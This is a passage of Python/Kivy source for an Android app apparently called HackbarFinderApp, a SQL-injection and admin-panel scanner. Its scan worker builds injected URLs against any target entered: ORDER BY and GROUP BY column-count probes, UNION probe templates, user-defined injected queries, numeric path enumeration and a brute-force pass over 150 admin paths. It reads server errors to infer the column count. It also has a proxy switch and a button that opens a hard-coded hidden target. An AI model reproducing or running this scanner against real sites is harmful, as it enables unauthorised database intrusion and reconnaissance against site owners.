            ("Download link", lambda *_: self._browse(self._link_target)),
            ("Add to reading list", lambda *_: self.log("[READING LIST]")),
            ("Share link", self._link_share),
        ]:
            b = Button(text=label, size_hint_y=None, height=dp(34),
                       background_normal="", background_color=PANEL_LIGHT,
                       color=TEXT, bold=True, font_size=dp(9.5), halign="left")
            b.bind(on_press=fn)
            layout.add_widget(b)
        b_close = Button(text="Cancel", size_hint_y=None, height=dp(32),
                         background_normal="", background_color=RED,
                         color=TEXT, bold=True, font_size=dp(10))
        b_close.bind(on_press=lambda *_: self._link_popup.dismiss() if self._link_popup else None)
        layout.add_widget(b_close)
        self._link_popup = Popup(title="Link Options", content=layout,
                                 size_hint=(0.88, 0.78),
                                 background_color=(0.06, 0.09, 0.14, 1))
        self._link_popup.open()

    def _link_copy_address(self, *_):
        Clipboard.copy(clean_result_url(self._link_target))
        self.log(f"[COPY ADDRESS] {self._link_target}")
        if self._link_popup:
            self._link_popup.dismiss()

    def _link_share(self, *_):
        Clipboard.copy(clean_result_url(self._link_target))
        if self._link_popup:
            self._link_popup.dismiss()

    def open_vpn_proxy_popup(self, *_):
        layout = BoxLayout(orientation="vertical", padding=dp(8), spacing=dp(6))
        layout.add_widget(Label(text="Vpn / Proxy Control", color=(0.85, 0.65, 1, 1),
                                bold=True, font_size=dp(11), size_hint_y=None, height=dp(22)))
        self._vpn_status_label = Label(
            text=(f"Status: CONNECTED via {_PROXY_URL}" if _PROXY_URL else "Status: DISCONNECTED"),
            color=GREEN if _PROXY_URL else MUTED, font_size=dp(9.5),
            size_hint_y=None, height=dp(20))
        layout.add_widget(self._vpn_status_label)
        self._proxy_input = TextInput(text=_PROXY_URL or "http://127.0.0.1:8080",
                                      multiline=False, size_hint_y=None, height=dp(36),
                                      background_color=PANEL, foreground_color=TEXT,
                                      font_size=dp(10))
        layout.add_widget(self._proxy_input)
        b_conn = style_btn(Button(text="Connect Proxy"), color=GREEN,
                           fg=(0.01, 0.05, 0.03, 1), fs=dp(9.5), h=dp(34))
        b_conn.bind(on_press=self.on_connect_proxy)
        layout.add_widget(b_conn)
        b_disc = style_btn(Button(text="Disconnect"), color=RED,
                           fg=TEXT, fs=dp(9.5), h=dp(34))
        b_disc.bind(on_press=self.on_disconnect_proxy)
        layout.add_widget(b_disc)
        b_close = style_btn(Button(text="Close"), color=PANEL_LIGHT,
                            fg=TEXT, fs=dp(9.5), h=dp(34))
        b_close.bind(on_press=lambda *_: self._proxy_popup.dismiss() if self._proxy_popup else None)
        layout.add_widget(b_close)
        self._proxy_popup = Popup(title="Vpn / Proxy Manager", content=layout,
                                  size_hint=(0.92, 0.62),
                                  background_color=(0.04, 0.06, 0.09, 1))
        self._proxy_popup.open()

    def on_connect_proxy(self, *_):
        global _PROXY_URL, _VPN_ACTIVE
        raw = (self._proxy_input.text if self._proxy_input else "").strip()
        if not raw:
            return
        if not raw.startswith(("http://", "https://", "socks5://")):
            raw = "http://" + raw
        _PROXY_URL = raw
        _VPN_ACTIVE = True
        self.log(f"[VPN] Proxy connected: {_PROXY_URL}")
        self.set_status(f"Proxy active: {_PROXY_URL}", GREEN)
        _android_toast("Proxy connected")
        if self._vpn_status_label:
            self._vpn_status_label.text = f"Status: CONNECTED via {_PROXY_URL}"
            self._vpn_status_label.color = GREEN

    def on_disconnect_proxy(self, *_):
        global _PROXY_URL, _VPN_ACTIVE
        _PROXY_URL = ""
        _VPN_ACTIVE = False
        self.log("[VPN] Proxy disconnected")
        self.set_status("Proxy disconnected", MUTED)
        _android_toast("Proxy disconnected")
        if self._vpn_status_label:
            self._vpn_status_label.text = "Status: DISCONNECTED"
            self._vpn_status_label.color = MUTED

    def on_dns_check(self, *_):
        raw = self.current_url()
        if not raw:
            return
        host = urllib.parse.urlparse(raw).hostname or raw.split("/")[0]
        self.set_status(f"DNS check: {host}", CYAN)
        threading.Thread(target=self._dns_worker, args=(host,), daemon=True).start()

    def _dns_worker(self, host: str):
        try:
            infos = socket.getaddrinfo(host, None)
            ips = sorted({i[4][0] for i in infos})
            self.log(f"[DNS LOCAL] {host} -> {', '.join(ips)}")
            self.set_status(f"DNS OK: {host} -> {ips[0] if ips else 'N/A'}", GREEN)
        except Exception as exc:
            self.log(f"[DNS LOCAL] {host} FAILED: {exc}")
            self.set_status(f"DNS FAILED: {host}", RED)

    def open_custom_query_popup(self, *_):
        layout = BoxLayout(orientation="vertical", padding=dp(8), spacing=dp(6))
        layout.add_widget(Label(text="Custom Queries", color=GREEN, bold=True,
                                font_size=dp(11), size_hint_y=None, height=dp(22)))
        self._custom_title_input = TextInput(hint_text="Title", multiline=False,
                                             size_hint_y=None, height=dp(36),
                                             background_color=PANEL, foreground_color=TEXT,
                                             font_size=dp(10))
        layout.add_widget(self._custom_title_input)
        self._custom_text_input = TextInput(hint_text="Query text / path", multiline=True,
                                            size_hint_y=None, height=dp(54),
                                            background_color=PANEL, foreground_color=TEXT,
                                            font_size=dp(10))
        layout.add_widget(self._custom_text_input)
        b_add = style_btn(Button(text="Save & Add Another"), color=GREEN,
                          fg=(0.01, 0.05, 0.03, 1), fs=dp(9.5), h=dp(34))
        b_add.bind(on_press=self.on_custom_add_another)
        layout.add_widget(b_add)
        b_close = style_btn(Button(text="Close"), color=PANEL_LIGHT,
                            fg=TEXT, fs=dp(9.5), h=dp(34))
        b_close.bind(on_press=lambda *_: self._custom_popup.dismiss() if self._custom_popup else None)
        layout.add_widget(b_close)
        self._custom_popup = Popup(title="Custom Query Manager", content=layout,
                                   size_hint=(0.94, 0.78),
                                   background_color=(0.04, 0.06, 0.09, 1))
        self._custom_popup.open()

    def on_custom_add_another(self, *_):
        title = (self._custom_title_input.text if self._custom_title_input else "").strip()
        query = (self._custom_text_input.text if self._custom_text_input else "").strip()
        if not query:
            return
        if not title:
            title = f"Custom #{len(self.custom_queries)+1}"
        self.custom_queries.append({"title": title, "query": query})
        self._save_custom_queries()
        self.log(f"[CUSTOM SAVED] {title} -> {query}")
        if self._custom_text_input:
            self._custom_text_input.text = ""

    def _resize_paths(self, *_):
        self.paths_label.height = max(self.paths_label.texture_size[1], dp(80))
        self.paths_label.width = max(self.paths_scroll.width - dp(6), dp(80))
        self.paths_label.text_size = (self.paths_label.width, None)

    def _resize_logs(self, *_):
        self.out.height = max(self.out.texture_size[1], dp(80))
        self.out.width = max(self.log_scroll.width - dp(6), dp(80))
        self.out.text_size = (self.out.width, None)

    def _flush_ui(self, dt):
        if self._dirty_logs:
            self._dirty_logs = False
            with self._lock:
                log_text = "\n".join(self.logs[-80:]) or "Console ready."
            if self.out.text != log_text:
                self.out.text = log_text
                self._resize_logs()
        if self._dirty_paths:
            self._dirty_paths = False
            with self._lock:
                path_text = "\n".join(self.path_lines[-200:]) or "Waiting for scan..."
            if self.paths_label.text != path_text:
                self.paths_label.text = path_text
                self._resize_paths()
        self.status.text = self.status_text
        self.status.color = self.status_color
        self.progress.value = self.progress_val

    def log(self, msg: str):
        with self._lock:
            self.logs.append(msg)
            if len(self.logs) > 450:
                self.logs = self.logs[-320:]
        self._dirty_logs = True

    def set_path_line(self, index: int, base_url: str, path_desc: str, status_tag: str = "[...]"):
        with self._lock:
            if len(self.path_lines) <= index:
                self.path_lines.append("")
            prefix = f"BASE: {base_url}\n" if index == 0 else ""
            self.path_lines[index] = f"{prefix}[{index + 1:03d}] {status_tag} {path_desc}"
            if len(self.path_lines) > 300:
                self.path_lines = self.path_lines[-250:]
        self._dirty_paths = True

    def set_status(self, text: str, color=MUTED):
        self.status_text = text
        self.status_color = color

    def set_url_box(self, url: str):
        self._push_url_history(url)
        Clock.schedule_once(lambda dt: setattr(self.url_input, "text", url), 0)

    def current_url(self) -> str:
        return self.url_input.text.strip().splitlines()[0].strip()

    def on_copy_link(self, *_):
        url = clean_result_url(self.current_url())
        if url:
            Clipboard.copy(url)
            self.log(f"[COPY] {url}")
            _android_toast("URL copied")

    def on_share_app(self, *_):
        share_text = f"{TITLE} by {DEV}\nTarget: {clean_result_url(self.current_url())}"
        try:
            from jnius import autoclass, cast
            PythonActivity = autoclass("org.kivy.android.PythonActivity")
            Intent = autoclass("android.content.Intent")
            String = autoclass("java.lang.String")
            activity = PythonActivity.mActivity
            intent = Intent(Intent.ACTION_SEND)
            intent.setType("text/plain")
            intent.putExtra(Intent.EXTRA_SUBJECT, cast("java.lang.CharSequence", String(f"{TITLE} - {DEV}")))
            intent.putExtra(Intent.EXTRA_TEXT, cast("java.lang.CharSequence", String(share_text)))
            activity.startActivity(Intent.createChooser(intent, cast("java.lang.CharSequence", String("Share X2.0"))))
        except Exception:
            Clipboard.copy(share_text)
            _android_toast("Copied share text")

    def on_piske_pe(self, *_):
        if not self.consent_cb.active:
            _android_toast("Please tick consent checkbox first")
            self.set_status("Consent required", RED)
            return
        self.set_url_box(HIDDEN_TARGET)
        self._browse(HIDDEN_TARGET)
        self.set_status("Browsing target...", CYAN)

    def on_back(self, *_):
        if self.webview is not None:
            Clock.schedule_once(lambda dt: self.webview.goBack(), 0)

    def on_forward(self, *_):
        if self.webview is not None:
            Clock.schedule_once(lambda dt: self.webview.goForward(), 0)

    def on_reload(self, *_):
        if self.webview is not None:
            Clock.schedule_once(lambda dt: self.webview.reload(), 0)
        self.on_execute()

    def on_stop(self, *_):
        self._stop_all("Stopped")

    def on_clear(self, *_):
        self.set_url_box("https://example.com")
        with self._lock:
            self.logs = []
            self.path_lines = []
        self._dirty_logs = True
        self._dirty_paths = True
        self._browse("about:blank")
        self.set_status("Cleared", MUTED)

    def on_paste(self, *_):
        try:
            txt = Clipboard.paste().strip()
            if txt:
                self.set_url_box(clean_result_url(txt.splitlines()[0].strip()))
                _android_toast("Pasted")
        except Exception:
            pass

    def on_execute(self, *_):
        url = clean_result_url(self.current_url())
        if not url.startswith(("http://", "https://")):
            _android_toast("Invalid URL")
            return
        self._push_url_history(url)
        self.set_url_box(url)
        self._browse(url)
        threading.Thread(target=self._load_single, args=(url,), daemon=True).start()

    def _load_single(self, url: str):
        code, body, _ = fetch(url)
        self.log(f"[HTTP {code}] {len(body)}B")
        self.set_status(f"HTTP {code} | {len(body)}B", GREEN if code == 200 else ORANGE)

    def _stop_all(self, reason: str):
        self.running = False
        self.scan_token += 1
        self.log(f"[STOP] {reason}")
        self.set_status(reason, RED)
        self.run_btn.disabled = False
        self.stop_btn.disabled = True

    def _stages(self, raw_url: str, mode: str, union_key: str):
        base = raw_url.rstrip("/")
        path_base = raw_url.split("?")[0].rstrip("/")
        tmpl = UNION.get(union_key, "")
        stages = []

        def add(name, kind, pattern):
            stages.append((name, kind, pattern))

        if mode == "order":
            add(f"ORDER BY 1..{MAX_PATHS}", "simple", base + "+ORDER+BY+{}--+-")
            return stages
        if mode == "group":
            add(f"GROUP BY 1..{MAX_PATHS}", "simple", base + "+GROUP+BY+{}--+-")
            return stages
        if mode == "paths 1..150":
            add(f"Numeric Paths 1..{MAX_PATHS}", "simple", path_base + "/{}")
            return stages
        if mode == "admin 1..150":
            add(f"Admin Paths 1..{MAX_PATHS}", "admin", path_base)
            return stages
        if mode == "union":
            if not tmpl:
                return []
            add("Union Probe", "simple", base + "+" + tmpl)
            return stages
        if mode == "custom":
            for item in self.custom_queries:
                q = item["query"].strip()
                u = q if q.startswith(("http://", "https://")) else raw_url.rstrip("/") + "+" + urllib.parse.quote(q, safe="+=&'\"()*,-_.")
                add(f"CUSTOM: {item['title']}", "custom", u)
            return stages

        add(f"ORDER BY 1..{MAX_PATHS}", "simple", base + "+ORDER+BY+{}--+-")
        add(f"GROUP BY 1..{MAX_PATHS}", "simple", base + "+GROUP+BY+{}--+-")
        if tmpl:
            add("Union Probe", "simple", base + "+" + tmpl)
        add(f"Numeric Paths 1..{MAX_PATHS}", "simple", path_base + "/{}")
        add(f"Admin Paths 1..{MAX_PATHS}", "admin", path_base)
        return stages

    def start_scan(self, *_):
        if not self.consent_cb.active:
            _android_toast("Please tick consent checkbox first")
            self.set_status("Consent required", RED)
            return
        raw_url = self.current_url()
        mode = self.mode.text
        if mode != "custom" and not raw_url.startswith(("http://", "https://")):
            _android_toast("Invalid target URL")
            self.set_status("Invalid URL", RED)
            return
        stages = self._stages(raw_url, mode, self.union_spinner.text)
        if not stages:
            _android_toast("No scan stages configured")
            self.set_status("No stages", ORANGE)
            return

        with self._lock:
            self.logs = []
            self.path_lines = [f"URL: {raw_url}"]
        self._dirty_logs = True
        self._dirty_paths = True

        self.scan_token += 1
        token = self.scan_token
        self.running = True
        self.column_count = None
        self.net_fail_streak = 0
        self.progress_val = 0
        self.run_btn.disabled = True
        self.stop_btn.disabled = False
        self.set_status(f"Scanning — {int(self.dwell)}s browse each...", CYAN)

        threading.Thread(
            target=self._scan_worker, args=(token, stages, raw_url, mode), daemon=True
        ).start()

    def _scan_worker(self, token, stages, raw_url, mode):
        is_custom = (mode == "custom")
        total = len(stages) if is_custom else len(stages) * MAX_PATHS
        done = 0
        path_idx = 1
        try:
            b_len = 0
            if not is_custom:
                b_code, b_body, _ = fetch(raw_url)
                b_len = len(b_body)
                self.log(f"[BASE] HTTP {b_code} | {b_len}B")

            for s_idx, (label, kind, pattern) in enumerate(stages, 1):
                if not self.running or token != self.scan_token:
                    break
                self.log(f"=== Stage {s_idx}/{len(stages)}: {label} ===")

                if kind == "admin":
                    urls = [
                        (i, pattern.rstrip("/") + "/" + p.lstrip("/"))
                        for i, p in enumerate(ADMIN_PATHS_150, 1)
                    ]
                elif kind == "custom":
                    urls = [(s_idx, pattern)]
                else:
                    urls = []
                    for i in range(1, MAX_PATHS + 1):
                        try:
                            u = pattern.format(i)
                        except Exception:
                            u = pattern + str(i)
                        urls.append((i, u))

                for i, u in urls:
                    if not self.running or token != self.scan_token:
                        break

                    self._current_result_url = u
                    self.set_path_line(path_idx, raw_url, u, "[RUN]")
                    path_idx += 1
                    self.set_url_box(u)
                    self._browse(u)
                    time.sleep(0.15)

                    start_t = time.monotonic()
                    while (
                        (time.monotonic() - start_t) < self.dwell
                        and self.running
                        and token == self.scan_token
                    ):
                        rem = self.dwell - (time.monotonic() - start_t)
                        self.set_status(
                            f"Browsing ({max(0, int(rem + 0.5))}s) | {u[-28:]}", CYAN)
                        time.sleep(0.2)

                    if not self.running or token != self.scan_token:
                        break

                    code, body, _ = fetch(u, timeout=5.0)
                    if not self.running or token != self.scan_token:
                        break

                    done += 1
                    self.progress_val = min(100, int(done * 100 / max(1, total)))

                    if code == 0:
                        self.net_fail_streak += 1
                        self.set_path_line(path_idx - 1, raw_url, u, "[0]")
                        if self.net_fail_streak >= 12:
                            self._stop_all("Network unreachable")
                            return
                        continue
                    else:
                        self.net_fail_streak = 0

                    if code >= 500:
                        prev = i - 1 if i > 1 else 0
                        if prev > 0 and not is_custom:
                            self.column_count = prev
                            self.log(f"[COLUMN] 500 at {i} -> columns ~ {prev}")
                        self.set_path_line(path_idx - 1, raw_url, u, f"[{code}]")
                    elif code == 200:
                        diff = len(body) - b_len if b_len else len(body)
                        tag = f"[200 {len(body)}B]" if not (b_len and abs(diff) > 80) else f"[200 DIFF {diff:+d}]"
                        self.set_path_line(path_idx - 1, raw_url, u, tag)
                    else:
                        self.set_path_line(path_idx - 1, raw_url, u, f"[{code}]")
        except Exception as exc:
            self.log(f"[ERR] {exc}")
        finally:
            Clock.schedule_once(lambda dt: self._finish(token), 0)

    def _finish(self, token):
        if token != self.scan_token:
            return
        self.running = False
        self.run_btn.disabled = False
        self.stop_btn.disabled = True
        self.set_status("Done", GREEN if self.column_count else MUTED)
        _android_toast("Scan finished")

    def stop_scan(self, *_):
        self._stop_all("Stopped by user")


class HackbarFinderApp(App):
    def build(self):
        self.title = TITLE
        return Root()


if __name__ == "__main__":
    HackbarFinderApp().run()